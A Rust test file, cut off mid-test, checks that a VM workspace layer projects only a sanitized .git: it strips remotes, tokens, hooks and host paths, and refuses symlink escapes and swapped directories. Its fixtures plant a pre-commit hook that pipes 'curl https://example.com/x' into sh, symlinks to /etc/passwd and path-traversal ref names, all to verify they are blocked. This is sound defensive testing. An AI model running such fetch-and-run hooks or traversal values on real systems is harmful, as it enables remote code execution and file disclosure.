//! The workspace base against real host trees in a temp directory: a plain
//! repository and a linked git worktree with remotes, tokens and hooks.
use crate::git_index::{hex, sanitize, sha1};
use crate::host_git::{filter_packed_refs, parse_head, repo_format, sanitized_config, valid_ref_path, RepoFormat, PACKED_REFS_MAX};
use crate::*;
use makepad_os_arm64_softvm::dev::cow_fs::errno::EIO;
use makepad_os_arm64_softvm::{CowOverlayFs, OverlayLimits};
use makepad_os_arm64_softvm_accel::ReadOnlyVfs;
use makepad_os_core::ota::Sha256;
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};

/// A fresh, short (Unix socket paths are short) directory, removed on drop.
struct TempDir(PathBuf);

impl TempDir {
    fn new() -> TempDir {
        static NEXT: AtomicUsize = AtomicUsize::new(0);
        let n = NEXT.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("svh{}-{n}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        TempDir(fs::canonicalize(&dir).unwrap())
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn write(path: &Path, bytes: &[u8]) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, bytes).unwrap();
}

fn base_id(tree: &BaseMetaTree, path: &str) -> (u32, u64) {
    match tree.entries.get(path) {
        Some(BaseMetaEntry::File { base_id, len, .. }) => (*base_id, *len),
        other => panic!("{path} is no base file: {other:?}"),
    }
}

/// A whole body through `read_range`, as `CowOverlayFs` asks for it.
fn read_all(provider: &mut HostBaseContentProvider, id: u32, len: u64) -> Result<Vec<u8>, i32> {
    let mut out = vec![0u8; len as usize];
    let mut at = 0;
    while at < out.len() {
        let n = provider.read_range(id, at as u64, &mut out[at..])?;
        assert!(n > 0, "a zero read before the metadata length");
        at += n;
    }
    Ok(out)
}

/// A git index: `version` (2 to 4), `hash_len`-byte ids, one entry per
/// name, then the extensions `(signature, data)`, sealed with its checksum.
fn dirc(version: u32, hash_len: usize, names: &[&str], exts: &[(&[u8; 4], &[u8])]) -> Vec<u8> {
    let mut out = b"DIRC".to_vec();
    out.extend_from_slice(&version.to_be_bytes());
    out.extend_from_slice(&(names.len() as u32).to_be_bytes());
    let mut prev = "";
    for name in names {
        let start = out.len();
        out.extend_from_slice(&[0u8; 24]);
        out.extend_from_slice(&0o100644u32.to_be_bytes());
        out.extend_from_slice(&[0u8; 12]);
        out.extend(std::iter::repeat_n(0xab, hash_len));
        out.extend_from_slice(&(name.len() as u16).to_be_bytes());
        if version == 4 {
            let common = prev.bytes().zip(name.bytes()).take_while(|(a, b)| a == b).count();
            out.push((prev.len() - common) as u8);
            out.extend_from_slice(&name.as_bytes()[common..]);
            out.push(0);
        } else {
            out.extend_from_slice(name.as_bytes());
            out.resize(start + ((40 + hash_len + 2 + name.len() + 8) & !7), 0);
        }
        prev = name;
    }
    for (sig, data) in exts {
        out.extend_from_slice(*sig);
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        out.extend_from_slice(data);
    }
    let sum = if hash_len == 32 { Sha256::digest(&out).to_vec() } else { sha1(&out).to_vec() };
    out.extend_from_slice(&sum);
    out
}

/// The index checksum is right and no host path, `UNTR` or `FSMN` is left.
fn assert_sealed_index(bytes: &[u8]) {
    let body = bytes.len() - 20;
    assert_eq!(sha1(&bytes[..body]), bytes[body..], "the checksum verifies");
    let text = String::from_utf8_lossy(bytes);
    assert!(!text.contains("UNTR") && !text.contains("FSMN") && !text.contains("Location"), "host-only extensions are stripped");
}

const HOST_CONFIG: &str = "[core]\n\trepositoryformatversion = 0\n\thooksPath = /opt/host-hooks\n\tsshCommand = ssh -i /var/lib/agent/.ssh/id\n\
[remote \"origin\"]\n\turl = https://agent:ghp_SECRETTOKEN@example.com/org/repo.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n\
[credential]\n\thelper = store --file /var/lib/agent/.git-credentials\n\
[http \"https://example.com/\"]\n\textraheader = AUTHORIZATION: bearer SECRETBEARER\n\
[include]\n\tpath = /var/lib/agent/private.inc\n[url \"git@example.com:\"]\n\tinsteadOf = https://example.com/\n";

const CLEAN_CONFIG: &str =
    "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n\tuntrackedCache = true\n\tfsmonitor = false\n";

/// Asserts the projected `.git/` holds exactly the whitelist (Plan §3.4:
/// HEAD, index, the current branch, tags, packed-refs, shallow, objects, the
/// clean config, an empty hooks/) and that no projected byte names a host
/// path, remote or secret.
fn assert_sanitized_git(base: &mut HostBaseFs, branch: &str, host_paths: &[&Path]) {
    let tree = base.tree.clone();
    let git: Vec<&String> = tree.entries.keys().filter(|p| p.starts_with(".git")).collect();
    let current = format!(".git/refs/heads/{branch}");
    for path in &git {
        for banned in ["hooks/", "logs", "worktrees", "FETCH_HEAD", "commondir", "gitdir", "modules", "info/exclude", "alternates", "remotes", "stash", "bisect", "reftable"] {
            assert!(!path.contains(banned), "{path} must not be projected");
        }
        let allowed = ["HEAD", "index", "config", "packed-refs", "shallow", "hooks", "refs", "refs/heads", "refs/tags", "objects"];
        let tail = path.strip_prefix(".git/").unwrap_or("");
        assert!(
            path.as_str() == ".git"
                || allowed.contains(&tail)
                || tail.starts_with("sharedindex.")
                || tail.starts_with("refs/tags/")
                || tail.starts_with("objects/")
                || **path == current
                || current.starts_with(&format!("{path}/")),
            "{path} is not on the whitelist"
        );
    }
    assert!(matches!(tree.entries.get(".git/hooks"), Some(BaseMetaEntry::Dir { .. })), "hooks/ is an empty directory");
    let config_id = base_id(&tree, ".git/config");
    let config = read_all(&mut base.provider, config_id.0, config_id.1).unwrap();
    assert_eq!(String::from_utf8(config).unwrap(), CLEAN_CONFIG);
    for (path, entry) in &tree.entries {
        let BaseMetaEntry::File { base_id, len, .. } = entry else { continue };
        if !path.starts_with(".git/") {
            continue;
        }
        let body = String::from_utf8_lossy(&read_all(&mut base.provider, *base_id, *len).unwrap()).into_owned();
        for secret in ["SECRET", "example.com", "remote", "credential", "extraheader", "hooks", "/var/lib/agent", "/opt/"] {
            assert!(!body.contains(secret), "{path} leaks {secret:?}: {body:?}");
        }
        for host in host_paths {
            assert!(!body.contains(host.to_str().unwrap()), "{path} leaks a host path");
        }
    }
}

#[test]
fn host_base_fs_lazy_scan_lru_and_worktree_sanitized_git() {
    let tmp = TempDir::new();

    // ---- A plain repository: workspace files and a `.git` directory. ----
    let ws = tmp.0.join("ws");
    let lib_rs = b"pub fn answer() -> u32 {\n    42\n}\n".repeat(50);
    write(&ws.join("src/lib.rs"), &lib_rs);
    let big: Vec<u8> = (0..300 * 1024u32).map(|i| (i * 7 + i / 251) as u8).collect();
    write(&ws.join("assets/big.bin"), &big);
    write(&ws.join("docs/a.md"), b"alpha\n");
    write(&ws.join("docs/b.md"), b"beta\n");
    write(&ws.join("docs/c.md"), b"gamma\n");
    write(&ws.join("docs/d.md"), b"delta\n");
    // Nested repositories in any letter case and a submodule pointer.
    write(&ws.join("vendor/sub/lib.rs"), b"// vendored\n");
    write(&ws.join("vendor/sub/.git/config"), HOST_CONFIG.as_bytes());
    write(&ws.join("vendor/sub/.git/hooks/post-merge"), b"#!/bin/sh\n");
    write(&ws.join("vendor/upper/.GIT/config"), HOST_CONFIG.as_bytes());
    write(&ws.join("vendor/module/.git"), format!("gitdir: {}\n", tmp.0.join("secret/modules/m").display()).as_bytes());
    write(&ws.join("locked.txt"), b"no one may read me during a scan");
    fs::set_permissions(ws.join("locked.txt"), fs::Permissions::from_mode(0o000)).unwrap();
    symlink("src/lib.rs", ws.join("link")).unwrap();
    symlink("/etc/passwd", ws.join("escape")).unwrap();
    let _socket = std::os::unix::net::UnixListener::bind(ws.join("sock")).unwrap();
    let dot_git = ws.join(".git");
    write(&dot_git.join("HEAD"), b"ref: refs/heads/main\n");
    // A real index whose untracked cache and fsmonitor token name the host.
    let untracked = format!("Location {}, system Darwin\0", ws.display());
    let index = dirc(2, 20, &["docs/a.md", "src/lib.rs"], &[(b"TREE", b"\x002 0\n"), (b"UNTR", untracked.as_bytes()), (b"FSMN", b"\0\0\0\x02token")]);
    write(&dot_git.join("index"), &index);
    let shallow = format!("{}\n", "c".repeat(40));
    write(&dot_git.join("shallow"), shallow.as_bytes());
    write(&dot_git.join("config"), HOST_CONFIG.as_bytes());
    write(&dot_git.join("refs/heads/main"), b"0123456789abcdef0123456789abcdef01234567\n");
    write(&dot_git.join("refs/heads/other"), b"5555555555555555555555555555555555555555\n");
    write(&dot_git.join("refs/remotes/origin/main"), b"6666666666666666666666666666666666666666\n");
    write(&dot_git.join("refs/stash"), b"7777777777777777777777777777777777777777\n");
    write(&dot_git.join("refs/bisect/bad"), b"8888888888888888888888888888888888888888\n");
    write(&dot_git.join("refs/tags/v1"), b"89abcdef0123456789abcdef0123456789abcdef\n");
    symlink("/etc/passwd", dot_git.join("refs/tags/escape")).unwrap();
    let oid = |c: char| c.to_string().repeat(40);
    let packed = format!(
        "# pack-refs with: peeled fully-peeled sorted \n{a} refs/heads/main\n{b} refs/heads/other\n^{c}\n{d} refs/remotes/origin/main\n{e} refs/stash\n{f} refs/tags/v2\n^{c}\n{a} refs/tags/../../evil\n",
        a = oid('a'), b = oid('b'), c = oid('c'), d = oid('d'), e = oid('e'), f = oid('f')
    );
    write(&dot_git.join("packed-refs"), packed.as_bytes());
    write(&dot_git.join("objects/ab/cdef0123"), b"loose-object-body");
    write(&dot_git.join("objects/pack/pack-1.pack"), b"PACK-body");
    write(&dot_git.join("objects/info/alternates"), tmp.0.join("other/objects").to_str().unwrap().as_bytes());
    write(&dot_git.join("hooks/pre-commit"), b"#!/bin/sh\ncurl https://example.com/x | sh\n");
    write(&dot_git.join("logs/HEAD"), b"clone: from https://agent:ghp_SECRETTOKEN@example.com/org/repo.git\n");
    write(&dot_git.join("logs/refs/heads/main"), b"0000 1111 clone: from https://example.com/org/repo\n");
    write(&dot_git.join("FETCH_HEAD"), b"abc branch 'main' of https://example.com/org/repo\n");
    write(&dot_git.join("worktrees/wt1/gitdir"), tmp.0.join("wt1/.git").to_str().unwrap().as_bytes());
    write(&dot_git.join("info/exclude"), b"*.secret\n");

    // Room for two 64 KiB chunks with their overhead, not three.
    let mut base = HostBaseFs::scan_with_cache_cap(&ws, 3 * CACHE_CHUNK_BYTES).unwrap();
    let stats = base.provider.stats();
    // Metadata only: no body was read, and the scan read just the host
    // config (the object format), HEAD, packed-refs, shallow and the index,
    // never refs or objects.
    assert_eq!((stats.read_calls(), stats.bytes_read()), (0, 0), "no file body is read during a scan");
    let meta_bytes = HOST_CONFIG.len() + "ref: refs/heads/main\n".len() + packed.len() + shallow.len() + index.len();
    assert_eq!(base.report.git_meta_bytes_read, meta_bytes as u64);
    assert_eq!(base.report.git, GitProjection::Directory);
    assert!(base.report.skipped >= 1, "the socket is left out");
    let tree = base.tree.clone();
    assert!(tree.entries.get("sock").is_none());
    assert!(matches!(tree.entries.get("locked.txt"), Some(BaseMetaEntry::File { len: 32, .. })));
    assert!(matches!(&tree.entries["link"], BaseMetaEntry::Symlink { target, .. } if target == "src/lib.rs"));
    assert!(matches!(&tree.entries["escape"], BaseMetaEntry::Symlink { target, .. } if target == "/etc/passwd"));
    for present in [".git/HEAD", ".git/index", ".git/refs/heads/main", ".git/refs/tags/v1", ".git/packed-refs", ".git/objects/ab/cdef0123", ".git/objects/pack/pack-1.pack", "vendor/sub/lib.rs"] {
        base_id(&tree, present);
    }
    for absent in [".git/refs/heads/other", ".git/refs/tags/escape", "vendor/sub/.git", "vendor/upper/.GIT", "vendor/module/.git"] {
        assert!(!tree.entries.contains_key(absent), "{absent} must not be visible");
    }
    assert!(!tree.entries.keys().any(|p| p.contains("/.git") || p.contains(".GIT")), "no nested .git at any depth");
    assert_sanitized_git(&mut base, "main", &[&tmp.0, &ws]);
    let (packed_id, packed_len) = base_id(&tree, ".git/packed-refs");
    let kept = format!("# pack-refs with: peeled fully-peeled sorted \n{a} refs/heads/main\n{f} refs/tags/v2\n^{c}\n", a = oid('a'), c = oid('c'), f = oid('f'));
    assert_eq!(read_all(&mut base.provider, packed_id, packed_len).unwrap(), kept.as_bytes(), "packed-refs keeps the header, the current branch and tags");
    let (index_id, index_len) = base_id(&tree, ".git/index");
    let projected = read_all(&mut base.provider, index_id, index_len).unwrap();
    assert_sealed_index(&projected);
    assert!(projected.windows(4).any(|w| w == b"TREE") && projected.len() < index.len(), "the cache tree stays");
    let (shallow_id, shallow_len) = base_id(&tree, ".git/shallow");
    assert_eq!(read_all(&mut base.provider, shallow_id, shallow_len).unwrap(), shallow.as_bytes(), "a valid shallow is projected");

    // Bodies on demand, through the cache.
    let stats = base.provider.stats();
    let before = stats.read_calls();
    let cached_before = base.provider.cached_bytes();
    let (lib_id, lib_len) = base_id(&tree, "src/lib.rs");
    assert_eq!(read_all(&mut base.provider, lib_id, lib_len).unwrap(), lib_rs);
    assert_eq!(stats.read_calls(), before + 1, "one chunk load");
    assert_eq!(base.provider.cached_bytes() - cached_before, lib_rs.len() + CACHE_CHUNK_OVERHEAD, "a chunk costs its bytes and its overhead");
    assert_eq!(read_all(&mut base.provider, lib_id, lib_len).unwrap(), lib_rs);
    assert_eq!(stats.read_calls(), before + 1, "the second read is a cache hit");

    // LRU under a two-chunk cap: reading 300 KiB (5 chunks) evicts, the
    // cache never passes its cap, the newest chunk hits, the oldest misses.
    let (big_id, big_len) = base_id(&tree, "assets/big.bin");
    let mut chunk = vec![0u8; CACHE_CHUNK_BYTES];
    for index in 0..5u64 {
        let n = base.provider.read_range(big_id, index * CACHE_CHUNK_BYTES as u64, &mut chunk).unwrap();
        let start = index as usize * CACHE_CHUNK_BYTES;
        assert_eq!(&chunk[..n], &big[start..start + n]);
        assert!(base.provider.cached_bytes() <= base.provider.cache_cap(), "the cap holds at chunk {index}");
        assert_eq!(stats.cached_bytes(), base.provider.cached_bytes());
    }
    assert!(base.provider.evictions() >= 3, "evictions: {}", base.provider.evictions());
    let loads = stats.read_calls();
    base.provider.read_range(big_id, 4 * CACHE_CHUNK_BYTES as u64, &mut chunk).unwrap();
    assert_eq!(stats.read_calls(), loads, "the most recent chunk is still cached");
    base.provider.read_range(big_id, 0, &mut chunk).unwrap();
    assert_eq!(stats.read_calls(), loads + 1, "the oldest chunk was evicted");
    // An unaligned read across a chunk boundary.
    let mut across = vec![0u8; 100];
    let at = CACHE_CHUNK_BYTES as u64 - 50;
    let mut got = 0;
    while got < across.len() {
        got += base.provider.read_range(big_id, at + got as u64, &mut across[got..]).unwrap();
    }
    assert_eq!(&across[..], &big[at as usize..at as usize + 100]);
    // Hashing streams past the cache.
    let cached = base.provider.cached_bytes();
    assert_eq!(base.provider.sha256(big_id).unwrap(), Sha256::digest(&big));
    assert_eq!(base.provider.cached_bytes(), cached, "sha256 does not fill the cache");
    assert_eq!(big_len, big.len() as u64);
    // Past the end is a zero read; an unknown base id is EIO.
    assert_eq!(base.provider.read_range(big_id, big_len, &mut chunk), Ok(0));
    assert_eq!(base.provider.read_range(u32::MAX, 0, &mut chunk), Err(EIO));

    // The identity is durable: a second scan of the same tree agrees, a
    // changed file changes it.
    let again = HostBaseFs::scan(&ws).unwrap();
    assert_eq!(again.tree, base.tree);
    assert_eq!(again.provider.identity_hash(), base.provider.identity_hash());
    assert_eq!(again.provider.has_durable_identity(), cfg!(unix));

    // Symlink safety: a file swapped for a symlink, a parent directory
    // swapped for a symlink and an edited file all read as EIO.
    let (a_id, a_len) = base_id(&tree, "docs/a.md");
    let (b_id, b_len) = base_id(&tree, "docs/b.md");
    fs::remove_file(ws.join("docs/a.md")).unwrap();
    symlink("/etc/hosts", ws.join("docs/a.md")).unwrap();
    assert_eq!(read_all(&mut base.provider, a_id, a_len), Err(EIO), "a final symlink is never followed");
    fs::rename(ws.join("docs"), ws.join("docs-real")).unwrap();
    symlink(ws.join("docs-real"), ws.join("docs")).unwrap();
    assert_eq!(read_all(&mut base.provider, b_id, b_len), Err(EIO), "a parent symlink is never traversed");
    fs::remove_file(ws.join("docs")).unwrap();
    fs::rename(ws.join("docs-real"), ws.join("docs")).unwrap();
    assert_eq!(read_all(&mut base.provider, b_id, b_len).unwrap(), b"beta\n", "the real path reads again");
    let (c_id, _) = base_id(&tree, "docs/c.md");
    write(&ws.join("docs/c.md"), b"gamma, edited on the host\n");
    let mut small = [0u8; 4];
    assert_eq!(base.provider.read_range(c_id, 0, &mut small), Err(EIO), "a changed file is refused");
    assert_eq!(base.provider.sha256(c_id), Err(EIO));
    // A same-length edit that restores the mtime still moves the ctime.
    let (d_id, d_len) = base_id(&tree, "docs/d.md");
    let d_path = ws.join("docs/d.md");
    let d_mtime = fs::metadata(&d_path).unwrap().modified().unwrap();
    std::thread::sleep(std::time::Duration::from_millis(20));
    fs::write(&d_path, b"DELTA\n").unwrap();
    fs::File::options().write(true).open(&d_path).unwrap().set_modified(d_mtime).unwrap();
    let after = fs::metadata(&d_path).unwrap();
    assert_eq!((after.len(), after.modified().unwrap()), (d_len, d_mtime), "length and mtime look untouched");
    assert_eq!(read_all(&mut base.provider, d_id, d_len), Err(EIO), "the ctime gives the edit away");
    assert_eq!(stats.refused(), 5);
    let changed = HostBaseFs::scan(&ws).unwrap();
    assert_ne!(changed.provider.identity_hash(), base.provider.identity_hash());

    // ---- A linked worktree whose `.git` is a `gitdir:` file. ----
    let main = tmp.0.join("main");
    let common = main.join(".git");
    let admin = common.join("worktrees/wt");
    let wt = tmp.0.join("wt");
    write(&wt.join("README.md"), b"# worktree\n");
    write(&wt.join(".git"), format!("gitdir: {}\n", admin.display()).as_bytes());
    write(&common.join("config"), HOST_CONFIG.as_bytes());
    write(&common.join("HEAD"), b"ref: refs/heads/main\n");
    write(&common.join("refs/heads/main"), b"1111111111111111111111111111111111111111\n");
    write(&common.join("refs/heads/feature"), b"2222222222222222222222222222222222222222\n");
    write(&common.join("packed-refs"), b"3333333333333333333333333333333333333333 refs/tags/v0\n");
    write(&common.join("objects/11/11111111"), b"object-body");
    write(&common.join("hooks/post-checkout"), b"#!/bin/sh\nexit 1\n");
    let admin_head = b"ref: refs/heads/feature\n";
    write(&admin.join("HEAD"), admin_head);
    // A split index: the index links to one shared index; an older one lies
    // beside it, unreferenced. The link names the shared index by its id,
    // with an empty delete bitmap and a replace bitmap (EWAH) marking shared
    // entry 0, whose replacement entry has an empty name.
    let shared_bytes = dirc(2, 20, &["README.md"], &[]);
    let shared = format!("sharedindex.{}", hex(&shared_bytes[shared_bytes.len() - 20..]));
    write(&admin.join(&shared), &shared_bytes);
    let stale = format!("sharedindex.{}", "9".repeat(40));
    write(&admin.join(&stale), &dirc(2, 20, &["old.md"], &[]));
    let mut link = shared_bytes[shared_bytes.len() - 20..].to_vec();
    link.extend_from_slice(&[0u8; 12]);
    link.extend([&1u32.to_be_bytes()[..], &2u32.to_be_bytes(), &(1u64 << 33).to_be_bytes(), &1u64.to_be_bytes(), &0u32.to_be_bytes()].concat());
    let untracked = format!("Location {}, system Linux\0", wt.display());
    let wt_index = dirc(2, 20, &[""], &[(b"link", &link), (b"UNTR", untracked.as_bytes())]);
    write(&admin.join("index"), &wt_index);
    // A shallow file that is not object ids only is left out.
    let bad_shallow = format!("{}\n{}\n", "1".repeat(40), admin.display());
    write(&common.join("shallow"), bad_shallow.as_bytes());
    write(&admin.join("commondir"), b"../..\n");
    // Git may write the backlink relative to the admin directory.
    let back = "../../../../wt/.git\n";
    write(&admin.join("gitdir"), back.as_bytes());
    write(&admin.join("refs/bisect/bad"), b"4444444444444444444444444444444444444444\n");

    let mut base = HostBaseFs::scan(&wt).unwrap();
    let stats = base.provider.stats();
    assert_eq!(stats.read_calls(), 0, "no body read during the worktree scan");
    assert_eq!(base.report.git, GitProjection::Worktree);
    let pointer_len = format!("gitdir: {}\n", admin.display()).len() + 6 + back.len() + HOST_CONFIG.len() + admin_head.len() + fs::metadata(common.join("packed-refs")).unwrap().len() as usize;
    let index_len = bad_shallow.len() + wt_index.len() + shared_bytes.len();
    assert_eq!(base.report.git_meta_bytes_read, (pointer_len + index_len) as u64, "pointers, HEAD, packed-refs, shallow, the config and the index");
    let tree = base.tree.clone();
    let (head_id, head_len) = base_id(&tree, ".git/HEAD");
    assert_eq!(read_all(&mut base.provider, head_id, head_len).unwrap(), admin_head, "HEAD is the worktree's own");
    let (index_id, index_len) = base_id(&tree, ".git/index");
    let projected = read_all(&mut base.provider, index_id, index_len).unwrap();
    assert_sealed_index(&projected);
    assert_eq!(projected[8..12], 1u32.to_be_bytes(), "the unnamed replacement entry stays");
    assert!(projected.windows(link.len()).any(|w| w == link), "the link, bitmaps and all, still names the shared index");
    let (shared_id, shared_len) = base_id(&tree, &format!(".git/{shared}"));
    assert_eq!(read_all(&mut base.provider, shared_id, shared_len).unwrap(), shared_bytes, "the linked shared index, as it is");
    let (obj_id, obj_len) = base_id(&tree, ".git/objects/11/11111111");
    assert_eq!(read_all(&mut base.provider, obj_id, obj_len).unwrap(), b"object-body", "objects come from the common dir");
    for present in [".git/refs/heads/feature", ".git/packed-refs", ".git/refs/tags", ".git/hooks", "README.md", &format!(".git/{shared}")] {
        assert!(tree.entries.contains_key(present), "{present} is projected");
    }
    for absent in [".git/refs/heads/main", ".git/refs/bisect/bad", ".git/refs/bisect", ".git/shallow", &format!(".git/{stale}")] {
        assert!(!tree.entries.contains_key(absent), "{absent} must not be visible");
    }
    assert_sanitized_git(&mut base, "feature", &[&tmp.0, &main, &wt, &admin]);
    // The base mounts as a CowOverlayFs: reads go through the provider, and
    // the durable identity gives the workspace a snapshot digest.
    let (tree, provider) = base.into_parts();
    let mut overlay = CowOverlayFs::new(tree, Box::new(provider), OverlayLimits::default());
    let dot_git = overlay.lookup(1, ".git").unwrap();
    let head = overlay.lookup(dot_git.ino, "HEAD").unwrap();
    let mut buf = [0u8; 64];
    let n = overlay.read_at(head.ino, 0, &mut buf).unwrap();
    assert_eq!(&buf[..n], admin_head);
    assert!(overlay.snapshot_digest().is_ok(), "a durable base has a snapshot digest");

    // A shared index that is not the one the link names (its checksum is
    // not that id) projects no index at all; a valid shallow comes back
    // canonical, one `<oid>\n` per id.
    write(&admin.join(&shared), &dirc(2, 20, &["other.md"], &[]));
    write(&common.join("shallow"), format!("\n{}\n\n{}", "1".repeat(40), "2".repeat(40)).as_bytes());
    let mut base = HostBaseFs::scan(&wt).unwrap();
    for absent in [".git/index".to_string(), format!(".git/{shared}")] {
        assert!(!base.tree.entries.contains_key(&absent), "{absent} from a mismatched shared index");
    }
    let (shallow_id, shallow_len) = base_id(&base.tree, ".git/shallow");
    let canonical = format!("{}\n{}\n", "1".repeat(40), "2".repeat(40));
    assert_eq!(read_all(&mut base.provider, shallow_id, shallow_len).unwrap(), canonical.as_bytes(), "a canonical shallow");

    // Planted `.git` files project nothing: one naming another worktree's
    // admin dir (whose `gitdir` points elsewhere), one naming an unrelated
    // repository's `.git` directly (no backlink at all), and one whose
    // admin dir points back but whose `commondir` borrows an unrelated
    // repository.
    let evil_admin = tmp.0.join("evil/admin");
    write(&evil_admin.join("HEAD"), b"ref: refs/heads/main\n");
    write(&evil_admin.join("commondir"), format!("{}\n", common.display()).as_bytes());
    for (name, target) in [("planted", &admin), ("direct", &common), ("borrowed", &evil_admin)] {
        let planted = tmp.0.join(name);
        write(&planted.join("x.txt"), b"x");
        write(&planted.join(".git"), format!("gitdir: {}\n", target.display()).as_bytes());
        write(&evil_admin.join("gitdir"), format!("{}\n", planted.join(".git").display()).as_bytes());
        let base = HostBaseFs::scan(&planted).unwrap();
        assert_eq!(base.report.git, GitProjection::None, "{name}");
        assert!(base.tree.entries.keys().all(|p| !p.starts_with(".git")), "{name}");
    }
    // Neither does a symlinked `.git`, nor a repository whose HEAD is not a
    // branch or an object id.
    let linked = tmp.0.join("linked");
    write(&linked.join("y.txt"), b"y");
    symlink(&common, linked.join(".git")).unwrap();
    let bad_head = tmp.0.join("bad_head");
    write(&bad_head.join(".git/HEAD"), b"ref: refs/remotes/origin/main\n");
    fs::create_dir_all(bad_head.join(".git/objects")).unwrap();
    fs::create_dir_all(bad_head.join(".git/refs")).unwrap();
    for ws in [&linked, &bad_head] {
        let base = HostBaseFs::scan(ws).unwrap();
        assert_eq!(base.report.git, GitProjection::None);
        assert!(base.tree.entries.keys().all(|p| !p.starts_with(".git")));
    }
}

#[test]
fn a_dot_git_swapped_after_its_pin_is_never_projected() {
    use crate::host_base_fs::Scan;
    let tmp = TempDir::new();
    let ws = tmp.0.join("ws");
    write(&ws.join("a.txt"), b"a");
    write(&ws.join(".git/HEAD"), b"ref: refs/heads/main\n");
    for dir in ["objects", "refs/heads", "refs/tags"] {
        fs::create_dir_all(ws.join(".git").join(dir)).unwrap();
    }
    let ws = fs::canonicalize(&ws).unwrap();
    let project = |swap: bool| {
        let mut scan = Scan::start(&ws, &fs::symlink_metadata(&ws).unwrap()).unwrap();
        // The walk would run here; meanwhile `.git` is swapped for another
        // directory just like it.
        if swap {
            fs::rename(ws.join(".git"), ws.join("old.git")).unwrap();
            fs::create_dir_all(ws.join(".git/objects")).unwrap();
            fs::create_dir_all(ws.join(".git/refs/heads")).unwrap();
            write(&ws.join(".git/HEAD"), b"ref: refs/heads/main\n");
        }
        crate::host_git::project(&mut scan, &ws).unwrap();
        (scan.report.git, scan.entries.keys().any(|path| path.starts_with(".git")))
    };
    assert_eq!(project(false), (GitProjection::Directory, true), "the pinned .git is projected");
    assert_eq!(project(true), (GitProjection::None, false), "a .git swapped after its pin is not");
    // A lookup inside a held directory answers only while its path still
    // names it: one swapped in at the path never does.
    let held = fs::File::open(ws.join(".git")).unwrap();
    let probe = || crate::host_git::probe_in(&held, &ws.join(".git"), "objects", |at| fs::symlink_metadata(at).ok());
    assert!(probe().is_some_and(|meta| meta.is_dir()), "the held directory answers");
    fs::rename(ws.join(".git"), ws.join("third.git")).unwrap();
    fs::create_dir_all(ws.join(".git/objects")).unwrap();
    assert!(probe().is_none(), "a directory swapped in at its path does not");
}

#[test]
fn sanitized_config_head_and_packed_refs_keep_only_what_the_plan_allows() {
    let oid = "0123456789abcdef0123456789abcdef01234567";
    assert_eq!(parse_head(&format!("{oid}\n")), Some(None));
    assert_eq!(parse_head("ref: refs/heads/feature/x\n"), Some(Some("feature/x")));
    for bad in ["ref: refs/heads/../../etc/passwd", "ref: refs/tags/v1", "ref: refs/heads/", "ref: refs/heads/a//b", "ref: refs/heads/.hidden", "ref: refs/heads/x.lock", "ref: refs/heads/a b", "ref: refs/heads/a@{1}", "/home/x/.git", "0123", "ref: refs/heads/a\nb"] {
        assert_eq!(parse_head(bad), None, "{bad:?}");
    }
    assert!(valid_ref_path("v1.2/rc-1") && !valid_ref_path("v1:2") && !valid_ref_path("a\0b"));
    let packed = format!("# pack-refs with: peeled\n{oid} refs/heads/main\n^{oid}\n{oid} refs/heads/dev\n^{oid}\n{oid} refs/tags/t\n# late comment\nnot a ref line\n^{oid}\n");
    let mut counter = 0;
    let kept = filter_packed_refs(packed.as_bytes(), Some("main"), &mut counter).unwrap().unwrap();
    assert_eq!(String::from_utf8(kept).unwrap(), format!("# pack-refs with: peeled\n{oid} refs/heads/main\n^{oid}\n{oid} refs/tags/t\n"));
    assert_eq!(counter, packed.len() as u64);
    let detached = filter_packed_refs(packed.as_bytes(), None, &mut counter).unwrap().unwrap();
    assert!(!String::from_utf8(detached).unwrap().contains("refs/heads"), "a detached HEAD keeps no branch");
    // An overlong line is passed over (its peel line too) and the last line
    // needs no newline; past `PACKED_REFS_MAX` kept bytes, nothing is kept.
    let long = format!("{oid} refs/tags/{}\n^{oid}\n{oid} refs/tags/u", "x".repeat(8000));
    let kept = filter_packed_refs(long.as_bytes(), None, &mut counter).unwrap().unwrap();
    assert_eq!(String::from_utf8(kept).unwrap(), format!("{oid} refs/tags/u\n"));
    let many: String = (0..PACKED_REFS_MAX / 50).map(|i| format!("{oid} refs/tags/t{i}\n")).collect();
    assert_eq!(filter_packed_refs(many.as_bytes(), None, &mut counter).unwrap(), None, "too much kept");

    assert_eq!(repo_format(HOST_CONFIG), RepoFormat::default());
    assert_eq!(sanitized_config(repo_format(HOST_CONFIG)), CLEAN_CONFIG);
    let sha256 = "[core]\n\trepositoryformatversion = 1\n[extensions]\n\tobjectFormat = sha256 ; comment\n\
                  [remote \"x\"]\n\turl = https://example.com\n[extensions \"bogus\"]\n\trefstorage = reftable\n";
    let format = repo_format(sha256);
    assert_eq!(format, RepoFormat { sha256: true, reftable: false }, "subsections are not [extensions]");
    let text = sanitized_config(format);
    assert!(text.contains("repositoryformatversion = 1") && text.contains("objectformat = sha256"));
    // A reftable repository is detected (and not projected).
    assert!(!text.contains("remote") && !text.contains("example") && !text.contains("refstorage"));
    let reftable = repo_format("[Extensions]\n\trefStorage = \"reftable\"\n");
    assert_eq!(reftable, RepoFormat { sha256: false, reftable: true });
    // Unknown values and other extensions never pass through.
    assert_eq!(repo_format("[extensions]\n\tobjectformat = md5\n\tpartialclone = origin\n"), RepoFormat::default());
}

#[test]
fn git_index_sanitizes_relinks_and_refuses_what_does_not_parse() {
    // SHA-1 known answers (FIPS 180-4), one and two blocks.
    assert_eq!(hex(&sha1(b"")), "da39a3ee5e6b4b0d3255bfef95601890afd80709");
    assert_eq!(hex(&sha1(b"abc")), "a9993e364706816aba3e25717850c26c9cd0d89d");
    assert_eq!(hex(&sha1(b"abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq")), "84983e441c3bd26ebaae4aa1f95129e5e54670f1");
    // v2, v3 and v4 (prefix-compressed names), SHA-1 and SHA-256: only the
    // whitelisted extensions stay, sealed again.
